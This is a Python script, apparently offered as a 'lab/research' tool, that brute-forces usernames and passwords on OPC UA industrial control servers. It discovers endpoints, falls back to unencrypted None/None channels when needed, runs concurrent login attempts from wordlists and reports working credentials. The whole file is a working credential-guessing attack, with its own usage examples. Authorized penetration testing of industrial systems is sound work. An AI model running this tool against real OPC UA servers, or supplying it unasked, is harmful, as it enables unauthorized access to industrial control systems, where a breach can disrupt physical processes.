#!/usr/bin/env python3
"""
opcua_bruteforce.py — simple OPC UA Username/Password brute-forcer (for lab/research use only)

Requires:
  pip install asyncua

Examples:
  # Auto-pick a compatible endpoint (may fall back to None/None)
  python3 opcua-bruteforce.py -t opc.tcp://<IP>:4840 -U users.txt -P passwords.txt -v

  # Force secure channel (Basic256Sha256/SignAndEncrypt) with client cert/key
  python3 opcua-bruteforce.py -t opc.tcp://<IP>:4840 \
      --policy Basic256Sha256 --mode SignAndEncrypt \
      --cert <CERTIFICATE> --key <KEY> \
      -U users.txt -P passwords.txt --stop-on-success -v

  # Insecure channel (for testing)
  python3 opcua_bruteforce.py -t opc.tcp://127.0.0.1:4840 --policy None --mode None \
      -u john -p password -v
"""

import argparse
import asyncio
import itertools
import sys
from typing import Iterable, List, Optional, Tuple

from asyncua import Client, ua

SUPPORTED_POLICY_URIS = {
    "http://opcfoundation.org/UA/SecurityPolicy#None": "None",
    "http://opcfoundation.org/UA/SecurityPolicy#Basic128Rsa15": "Basic128Rsa15",
    "http://opcfoundation.org/UA/SecurityPolicy#Basic256": "Basic256",
    "http://opcfoundation.org/UA/SecurityPolicy#Basic256Sha256": "Basic256Sha256",
    # Intentionally NOT listing Aes128_Sha256_RsaOaep as many clients don't support it
}
SEC_POLICIES = list({v for v in SUPPORTED_POLICY_URIS.values()})
SEC_POLICIES.append("Aes128_Sha256_RsaOaep")  # allow as CLI option, we may reject at runtime
SEC_MODES = ["None", "Sign", "SignAndEncrypt"]


def read_lines(path: str) -> List[str]:
    with open(path, "r", encoding="utf-8", errors="ignore") as f:
        return [ln.strip() for ln in f if ln.strip()]


def build_pairs(args) -> Iterable[Tuple[str, str]]:
    users: List[str] = []
    pwds: List[str] = []

    if args.user:
        users = [args.user]
    if args.users:
        users = read_lines(args.users)

    if args.password:
        pwds = [args.password]
    if args.passwords:
        pwds = read_lines(args.passwords)

    if not users or not pwds:
        raise SystemExit("You must provide at least one username and one password "
                         "(use -u/--user or -U/--users, and -p/--password or -P/--passwords).")
    return itertools.product(users, pwds)


async def get_endpoints(target: str, timeout: float):
    probe = Client(target, timeout=timeout)
    try:
        return await probe.connect_and_get_server_endpoints()
    finally:
        try:
            await probe.disconnect()
        except Exception:
            pass


def policy_uri_to_name(uri: str) -> str:
    return SUPPORTED_POLICY_URIS.get(uri, uri.split("#")[-1] if "#" in uri else uri)


def choose_endpoint(endpoints, desired_policy: Optional[str], desired_mode: Optional[str], verbose=False):
    """Pick a compatible endpoint. Prefer exact match; otherwise choose best supported secure; otherwise None/None."""
    # Normalize desired
    desired_policy = desired_policy or None
    desired_mode = desired_mode or None

    # Helper to stringify endpoint policy/mode
    def ep_policy_name(ep) -> str:
        return policy_uri_to_name(ep.SecurityPolicyUri)

    def ep_mode_name(ep) -> str:
        # ua.MessageSecurityMode.None_ => 'None'
        return ep.SecurityMode.name.replace("_", "")

    # 1) Exact requested match
    if desired_policy and desired_mode:
        for ep in endpoints:
            if ep_policy_name(ep) == desired_policy and ep_mode_name(ep) == desired_mode:
                if verbose:
                    print(f"[i] Exact endpoint match: {ep.EndpointUrl} | {ep_mode_name(ep)}/{ep_policy_name(ep)}")
                return ep

    # 2) Best supported secure endpoint (SignAndEncrypt > Sign) with Basic256Sha256 > Basic256 > Basic128Rsa15
    priority = {"Basic256Sha256": 3, "Basic256": 2, "Basic128Rsa15": 1}
    best = None
    best_score = -1
    for ep in endpoints:
        pol = ep_policy_name(ep)
        mode = ep_mode_name(ep)
        if pol in priority and mode in ("SignAndEncrypt", "Sign"):
            score = priority[pol] + (0.1 if mode == "Sign" else 0.2)  # prefer SignAndEncrypt slightly
            if score > best_score:
                best = ep
                best_score = score
    if best:
        if verbose:
            print(f"[i] Selected secure endpoint: {best.EndpointUrl} | {ep_mode_name(best)}/{ep_policy_name(best)}")
        return best

    # 3) Fallback to None/None if available
    for ep in endpoints:
        if ep_policy_name(ep) == "None" and ep_mode_name(ep) == "None":
            if verbose:
                print(f"[i] Falling back to None/None endpoint: {ep.EndpointUrl}")
            return ep

    # 4) Nothing we can do
    raise SystemExit("No compatible endpoint found (server may only offer unsupported policies like Aes128_Sha256_RsaOaep).")


def build_security_string(policy_name: str, mode_name: str, cert: Optional[str], key: Optional[str]) -> Optional[str]:
    """
    asyncua expects:
      'None,None'               (insecure)
      'Basic256Sha256,Sign'     (no cert/key provided)
      'Basic256Sha256,SignAndEncrypt,client.pem,client.key' (secure with cert/key)
    """
    if policy_name == "None" and mode_name == "None":
        return "None,None"
    if cert and key:
        return f"{policy_name},{mode_name},{cert},{key}"
    return f"{policy_name},{mode_name}"


def apply_security(client: Client, secstr: Optional[str]) -> None:
    if secstr:
        client.set_security_string(secstr)


async def try_login(target: str, secstr: str, user: str, pwd: str, timeout: float, delay: float, verbose: bool) -> Tuple[bool, str, str]:
    client = Client(target, timeout=timeout)
    apply_security(client, secstr)
    client.set_user(user)
    client.set_password(pwd)
    try:
        await client.connect()
        await client.disconnect()
        return True, user, pwd
    except Exception as e:
        if verbose:
            print(f"[-] {user}:{pwd} -> {e}")
        return False, user, pwd
    finally:
        if delay > 0:
            await asyncio.sleep(delay)


async def main():
    ap = argparse.ArgumentParser(description="OPC UA Username/Password brute-forcer (lab/research use only)")
    ap.add_argument("-t", "--target", required=True, help="OPC UA endpoint URL (e.g. opc.tcp://127.0.0.1:4840)")
    ap.add_argument("-u", "--user", help="Single username")
    ap.add_argument("-U", "--users", help="File with usernames, one per line")
    ap.add_argument("-p", "--password", help="Single password")
    ap.add_argument("-P", "--passwords", help="File with passwords, one per line")

    ap.add_argument("--policy", choices=SEC_POLICIES, help="Desired security policy (default: auto)")
    ap.add_argument("--mode", choices=SEC_MODES, help="Desired security mode (default: auto)")
    ap.add_argument("--cert", help="Client certificate PEM (optional; needed by some servers for secure channels)")
    ap.add_argument("--key", help="Client private key PEM (optional; needed by some servers for secure channels)")

    ap.add_argument("--concurrency", type=int, default=8, help="Parallel attempts (default: 8)")
    ap.add_argument("--delay", type=float, default=0.0, help="Delay seconds between attempts (per attempt)")
    ap.add_argument("--timeout", type=float, default=5.0, help="Client timeout seconds (default: 5)")
    ap.add_argument("--stop-on-success", action="store_true", help="Stop after first successful login")
    ap.add_argument("-v", "--verbose", action="store_true", help="Verbose errors")
    args = ap.parse_args()

    pairs = list(build_pairs(args))

    # Discover endpoints and choose a compatible one
    if args.verbose:
        print(f"[i] Enumerating endpoints from {args.target} ...")
    eps = await get_endpoints(args.target, args.timeout)
    if not eps:
        raise SystemExit("No endpoints returned by server.")

    chosen = choose_endpoint(eps, args.policy, args.mode, verbose=args.verbose)
    pol_name = policy_uri_to_name(chosen.SecurityPolicyUri)
    mode_name = chosen.SecurityMode.name.replace("_", "")
    if pol_name == "Aes128_Sha256_RsaOaep":
        raise SystemExit("Chosen endpoint requires Aes128_Sha256_RsaOaep which this client likely doesn't support. "
                         "Enable Basic256Sha256 on the server or force --policy/--mode to a supported option.")

    secstr = build_security_string(pol_name, mode_name, args.cert, args.key)
    if args.verbose:
        print(f"[i] Using endpoint: {chosen.EndpointUrl}")
        print(f"[i] Security: {pol_name}/{mode_name}" + (f" with cert/key" if args.cert and args.key else ""))

    # Run attempts with concurrency
    print(f"[i] Starting {len(pairs)} attempts (concurrency={args.concurrency})")
    sem = asyncio.Semaphore(max(1, args.concurrency))

    success: Optional[Tuple[str, str]] = None
    tasks: List[asyncio.Task] = []

    async def handle_task(task):
        nonlocal success
        ok, u, p = await task
        if ok:
            print(f"[+] SUCCESS: {u}:{p}")
            success = (u, p)
            return True
        return False

    loop = asyncio.get_event_loop()
    for user, pwd in pairs:
        tasks.append(loop.create_task(try_login(chosen.EndpointUrl, secstr, user, pwd, args.timeout, args.delay, args.verbose)))
        if len(tasks) >= args.concurrency:
            for fut in asyncio.as_completed(tasks):
                if await handle_task(fut) and args.stop_on_success:
                    for t in tasks:
                        t.cancel()
                    print("[i] Stopping early due to --stop-on-success")
                    if success:
                        sys.exit(0)
            tasks = []

    # Drain remaining
    for fut in asyncio.as_completed(tasks):
        if await handle_task(fut) and args.stop_on_success:
            print("[i] Stopping early due to --stop-on-success")
            if success:
                sys.exit(0)

    if success:
        sys.exit(0)
    else:
        print("[-] No valid credentials found")
        sys.exit(1)


if __name__ == "__main__":
    try:
        asyncio.run(main())
    except KeyboardInterrupt:
        print("\n[!] Interrupted by user")
        sys.exit(130)
